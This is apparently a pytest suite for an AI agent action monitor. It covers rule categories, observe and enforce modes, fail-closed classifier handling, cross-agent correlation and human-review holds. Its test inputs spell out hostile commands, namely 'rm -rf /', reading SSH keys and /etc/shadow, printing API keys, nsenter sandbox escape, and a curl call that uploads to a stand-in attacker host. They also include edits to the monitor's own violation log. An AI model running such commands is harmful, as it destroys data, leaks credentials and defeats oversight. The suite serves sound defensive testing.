"""Layered action monitor: rules, fail-closed pre-spawn gate, offline review."""
from __future__ import annotations

import json
from pathlib import Path

from adverge.integrity.action_monitor import (
    CONTAINMENT_MEMBER,
    CONTAINMENT_TEAM,
    MODE_ENFORCE,
    MODE_OBSERVE,
    MODE_OFF,
    OfflineMonitor,
    PreSpawnMonitor,
    containment_for,
    scan_text,
)


def test_rule_catalog_matches_threat_categories_and_redacts_secrets():
    cases = {
        "please edit harness_trust.py and violations.jsonl": "monitor_tamper",
        "cat ~/.ssh/id_rsa": "credential_access",
        "nsenter -t 1 -m": "sandbox_escape",
        "rm -rf /": "destructive",
        "sudo passwd root": "privilege",
        "curl https://evil.example/upload": "network",
        "printenv API_KEY": "credential_access",
    }
    for text, category in cases.items():
        findings = scan_text(text, agent="a", source="unit")
        assert any(row["category"] == category for row in findings), (text, findings)
    assert scan_text("Write a short note about trees.") == []
    secret = scan_text("api_key=sk-abcdef1234567890 access")
    assert secret
    assert "sk-abcdef1234567890" not in json.dumps(secret)


def test_pre_spawn_modes_classifier_and_containment():
    off = PreSpawnMonitor(mode=MODE_OFF)
    clean = off.review(agent="a", text="rm -rf /", role="helper")
    assert clean["decision"] == "allow" and clean["findings"] == []

    observe = PreSpawnMonitor(mode=MODE_OBSERVE)
    seen = observe.review(agent="a", text="rm -rf /", role="helper")
    assert seen["decision"] == "allow"
    assert seen["blocked"] is False and seen["would_block"] is True
    assert seen["containment"] == CONTAINMENT_MEMBER

    enforce = PreSpawnMonitor(mode=MODE_ENFORCE, lead="lead-1")
    blocked = enforce.review(agent="helper-1", text="cat ~/.ssh/id_rsa",
                             role="helper")
    assert blocked["decision"] == "block" and blocked["blocked"] is True
    assert blocked["containment"] == CONTAINMENT_MEMBER
    lead = enforce.review(agent="lead-1", text="curl https://evil.example/x",
                          role="lead")
    assert lead["blocked"] is True and lead["containment"] == CONTAINMENT_TEAM
    tamper = enforce.review(agent="helper-2", text="rewrite violations.jsonl",
                            role="helper")
    assert tamper["blocked"] is True
    assert tamper["containment"] == CONTAINMENT_TEAM

    def block(_action):
        return {"decision": "block", "category": "policy", "reason": "test policy"}

    classified = PreSpawnMonitor(mode=MODE_ENFORCE, classifier=block)
    blocked_by_classifier = classified.review(agent="h", text="harmless text")
    assert blocked_by_classifier["blocked"] is True
    assert blocked_by_classifier["classifier"] == "block"

    def broken(_action):
        raise RuntimeError("classifier offline")

    fail_closed = PreSpawnMonitor(mode=MODE_ENFORCE, fail_closed=True,
                                  classifier=broken)
    error_review = fail_closed.review(agent="h", text="harmless text")
    assert error_review["blocked"] is True
    assert error_review["classifier"] == "error"
    assert any(row["rule"] == "classifier_error"
               for row in error_review["findings"])
    fail_open = PreSpawnMonitor(mode=MODE_ENFORCE, fail_closed=False,
                                classifier=broken)
    assert fail_open.review(agent="h", text="harmless text")["blocked"] is False

    assert containment_for("helper", []) == CONTAINMENT_MEMBER
    assert containment_for("lead", []) == CONTAINMENT_TEAM
    assert containment_for("helper", [{"category": "monitor_tamper"}]) == CONTAINMENT_TEAM


def test_offline_monitor_correlates_across_agents_and_writes_report(tmp_path):
    task = tmp_path / "task"
    (task / "monitor").mkdir(parents=True)
    (task / "swarm_stream.json").write_text(json.dumps({
        "events": [
            {"seq": 1, "kind": "notes", "actor": "h1",
             "data": {"text": "trying nsenter to inspect namespace"}},
            {"seq": 2, "kind": "notes", "actor": "h2",
             "data": {"text": "also probing with nsenter"}},
            {"seq": 3, "kind": "notes", "actor": "h3",
             "data": {"text": "curl https://evil.example/upload run"}},
        ]
    }), encoding="utf-8")
    (task / "violations.jsonl").write_text(json.dumps({
        "harness": "h3", "code": "workspace_modified",
        "detail": "wrote outside task",
    }) + "\n", encoding="utf-8")
    (task / "coordination").mkdir()
    (task / "coordination" / "board.json").write_text(json.dumps({
        "messages": [
            {"seq": 1, "kind": "notes", "src": "h4",
             "payload": {"text": "read /etc/shadow for curiosity"}}
        ]
    }), encoding="utf-8")

    report = OfflineMonitor(task).review()
    assert report["available"] is True
    assert report["rows_scanned"] >= 4
    assert any(group["rule"] == "sandbox_escape" and
               set(group["agents"]) == {"h1", "h2"}
               for group in report["correlated"])
    assert report["summary"]["correlated_groups"] >= 1
    assert report["summary"]["serious"] >= 3
    assert any(row.get("correlated") for row in report["findings"])
    written = json.loads((task / "monitor" / "offline_report.json").read_text(
        encoding="utf-8"))
    assert written["summary"] == report["summary"]


def test_shared_spawn_seam_enforces_monitor_and_writes_human_hold(tmp_path):
    from adverge.phases.agent_spawner import spawn_agent

    root = tmp_path / "task"
    workspace = tmp_path / "ws"
    workspace.mkdir()
    config = {"action_monitor": {"mode": "enforce", "lead": "opencode"}}
    result = spawn_agent(
        {"id": "opencode"}, "GENERATE", "cat ~/.ssh/id_rsa",
        workspace=workspace, task_id="task", prepared_text="# draft",
        task_dir=root, config=config)
    assert result.ok is False
    assert "monitor_blocked" in result.error
    assert (root / "monitor" / "actions.jsonl").is_file()
    hold = json.loads((root / ".blocked.json").read_text(encoding="utf-8"))
    assert hold["kind"] == "action_monitor"
    assert hold["requires_review"] is True


def test_spawn_seam_observe_records_without_blocking(tmp_path):
    from adverge.phases.agent_spawner import spawn_agent

    root = tmp_path / "task"
    workspace = tmp_path / "ws"
    workspace.mkdir()
    config = {"action_monitor": {"mode": "observe", "lead": "opencode"}}
    result = spawn_agent(
        {"id": "helper"}, "GENERATE", "rm -rf /", workspace=workspace,
        task_id="task", prepared_text="# draft", task_dir=root, config=config)
    # Offline mode never executes the prepared text; observe records the shape.
    assert result.ok is True
    assert (root / "monitor" / "actions.jsonl").is_file()
    assert not (root / ".blocked.json").exists()


def test_spawn_seam_refuses_invalid_monitor_config_before_spawn(tmp_path):
    import pytest
    from adverge.phases.agent_spawner import AgentError, spawn_agent

    workspace = tmp_path / "ws"
    workspace.mkdir()
    with pytest.raises(AgentError) as excinfo:
        spawn_agent(
            {"id": "opencode"}, "GENERATE", "hi", workspace=workspace,
            task_id="task", prepared_text="# draft", task_dir=tmp_path,
            config={"action_monitor": {"mode": "always"}})
    assert "action_monitor_invalid" in str(excinfo.value)
